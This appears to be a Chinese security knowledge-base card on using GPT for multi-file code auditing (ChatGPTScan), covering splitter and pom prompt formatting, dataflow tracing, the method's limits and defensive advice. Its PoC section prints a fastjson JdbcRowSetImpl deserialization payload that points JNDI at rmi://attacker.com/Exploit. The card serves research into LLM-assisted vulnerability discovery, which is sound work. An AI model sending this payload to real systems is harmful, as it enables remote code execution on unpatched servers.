---
id: code-analysis-vuln-discovery-chatgptscan-multifile-sast-prompt
title: ChatGPTScan 式多文件批量代码审计：spliter 分文件 + pom 依赖清单喂入，GPT 按 source-sink-dataflow 跨 Controller/Service/Impl 关联并输出带 URL 的 PoC
type: scenario
domain: code-analysis
path: code-analysis/vuln-discovery
technique: llm-multifile-spliter-sast-prompt
aliases:
- ChatGPTScan
- ChatGPTScan-SAST
- GPT 批量代码审计
- 多文件关联审计
- spliter-start 分块
- pom 依赖喂入
- MVC 调用链识别
tags:
- ai-security
- llm
- code-analysis
- sast
- prompt
- source-sink
- java
- fastjson
- token-limit
- hallucination
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V737
  verified_at: '2026-11-14T06:47:36+08:00'
  notes: 已对照原文与 10 张图核对：spliter/pom 边界 prompt、Spring Boot controller→service→UserServiceImpl(JSONObject.parseObject) 数据流、pom fastjson 1.2.24、GPT-3.5 输出 JdbcRowSetImpl @type PoC 与调用过程、WrongServiceImpl 干扰测试、4097 tokens 超限日志、GPT-4 在 PHP 无字母数字挑战中 getFlag/URL 编码/十六进制转义等错误方案均与原文一致。卡中三类边界（token/幻觉/严格约束）表述未夸大。dedup 候选均 new/related（ast-chain-per-link、long-context、tabby MCP），非同链。未调用模型，未验证 PHP payload（原文最终 payload 未给出）。
---

## 一句话结论

把 Web 项目按文件切成 `-----spliter-start-----`…`-----spliter-end-----` 块、依赖清单单独用 `-----pom-start-----`…`-----pom-end-----` 包裹后一次性喂给 GPT，并要求输出「是否存在漏洞/什么漏洞/PoC/带 URL 的 PoC/调用过程」，模型会按 source-sink-dataflow 而非“框架-文件”关联 Controller→Service→ServiceImpl 调用链；在 Spring Boot fastjson 案例中它正确给出 `JdbcRowSetImpl` 的 `@type` JSON 与 POST PoC，但受 token 上限与幻觉影响，必须对结果做人工复核与验证。

## 原理

- **多文件拼接让模型看到完整数据流**：一次请求里同时提供 Controller（入口参数）、Service 接口、实现类与 pom 依赖，模型才能把 `@RequestBody String str` → `userService.getUser(str)` → `JSONObject.parseObject(str)` 串成 source→sink；依赖清单里的 `fastjson 1.2.24` 进一步帮助模型选中对应 gadget。
- **分块标记的作用**：`-----spliter-start-----`/`-----spliter-end-----` 明确文件边界，`-----pom-start-----`/`-----pom-end-----` 标识依赖文件，避免模型把不同文件的内容混在一起；这也是 ChatGPTScan-SAST 预处理阶段的约定格式。
- **模型理解调用关系**：测试在 Service 旁加入干扰实现 `WrongServiceImpl.getUser`，模型仍能把调用对应到 `UserServiceImpl.getUser`，说明它不是按文件名/框架模板猜，而是按方法签名与调用关系走数据流。
- **为什么输出带 URL 的 PoC**：把入口路径、方法、Content-Type 与 payload 一起给出，便于直接构造请求验证，减少人工补全成本。
- **边界一：token 上限**：模型上下文有硬限制（原文日志为 `maximum context length is 4097 tokens`），大文件预处理后仍可能超限，超限的代码根本传不进模型，多文件关联能力随之失效。
- **边界二：幻觉**：模型会杜撰不存在或不合理的代码/结论；在代码审计场景中可能编造调用链、函数或漏洞。
- **边界三：严格约束任务表现差**：在 PHP 无字母数字命令执行这类存在正则/字符集严格限制的挑战里，模型反复给出包含字母的答案，或改用 URL 编码、八进制/十六进制、`chr()` 等同样违反约束的方案，多次提示纠正后才可能得到可用结果；涉及正则的场景整体表现较差。

## 触发条件

- 有目标 Web 项目源码（至少入口、服务层、关键工具类与依赖清单）。
- 可使用 GPT/本地 LLM 的 API 或 Web 接口，单次请求的上下文能容纳切片后的代码块。
- 审计者具备框架与漏洞基础，能识别模型输出的幻觉并做验证。

## 利用步骤

1. 收集源码：Controller/Service/ServiceImpl、工具类与 `pom.xml`/`package.json` 等依赖清单。
2. 预处理：按文件用 `-----spliter-start-----`/`-----spliter-end-----` 包裹，依赖用 `-----pom-start-----`/`-----pom-end-----` 包裹；超长项目先按目录/关键字初筛或按 AST 链路分块。
3. 构造 prompt：说明每个代码文件的边界与依赖文件边界，要求判断漏洞、漏洞类型、PoC、带 URL 的 PoC 以及从请求到触发的调用过程。
4. 解析模型输出：优先挑出带 URL 的 PoC，在测试环境构造请求验证；对无法验证的结论标记为疑似。
5. 对超 token 的块拆小重试，或先做静态分析（AST/CodeQL/Semgrep）提取 source-sink 链再逐链提问。
6. 人工复核：检查模型给出的函数/类是否真实存在、依赖版本是否匹配，防止幻觉引入误报/漏报。

## PoC

输入模板（文件与依赖边界）：

```text
下面是一个 Web 应用的源代码，每一个代码文件以 -----spliter-start----- 开头，
以 -----spliter-end----- 结尾；依赖文件以 -----pom-start----- 开头，
以 -----pom-end----- 结尾。这个 Web 应用是否存在漏洞，如果存在，是什么漏洞，
给出 PoC 以及带 URL 的 PoC，以及从收到请求到漏洞触发的调用过程。

-----spliter-start-----
<Controller / Service / ServiceImpl 源码>
-----spliter-end-----
-----pom-start-----
<dependency 列表，如 com.alibaba:fastjson:1.2.24>
-----pom-end-----
```

原文测试中模型输出的 PoC（fastjson 反序列化示例）：

```http
POST /test/fastjson HTTP/1.1
Host: example.com
Content-Type: application/json

{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://attacker.com/Exploit","autoCommit":true}
```

模型同时给出了 `JdbcRowSetImpl` 构造、JNDI lookup 与远程类加载的调用过程说明。

## 变体与关联

- 与 AST source→sink 链路提取 + 逐链独立 LLM 分析卡 [[code-analysis-vuln-discovery-ast-chain-per-link-llm-audit-workflow]] 互补：先静态提取链可规避 token 上限。
- 强制模型输出数据流路径以过滤幻觉的思路见 [[code-analysis-vuln-discovery-llmsan-dataflow-path-sanitizer-pipeline]]；Python 专用五阶段 prompt 见 [[code-analysis-vuln-discovery-llm-sast-vulnhuntr-python-audit-pipeline]]。
- 工具化形态：ChatGPTScan-SAST Web 版、burpgpt、Auto-GPT；本地模型可换 ChatGLM/GPT4All。
- 严格约束/正则场景不应依赖模型直接给出正确 payload，需人工构造并验证。

## 检测与防御

- 把 LLM 审计定位为“助理”：输出必须人工复核与动态验证，不能直接作为漏洞结论。
- 对超长项目采用分块 + AST/数据流预筛，避免把整包源码硬塞进上下文。
- 注意数据安全：源码与配置可能含密钥，发送到第三方 API 前脱敏；优先本地模型或私有部署。
- 对模型幻觉建立核对清单（类/方法/依赖版本是否真实存在），并用 SAST、单元测试与动态扫描交叉验证。
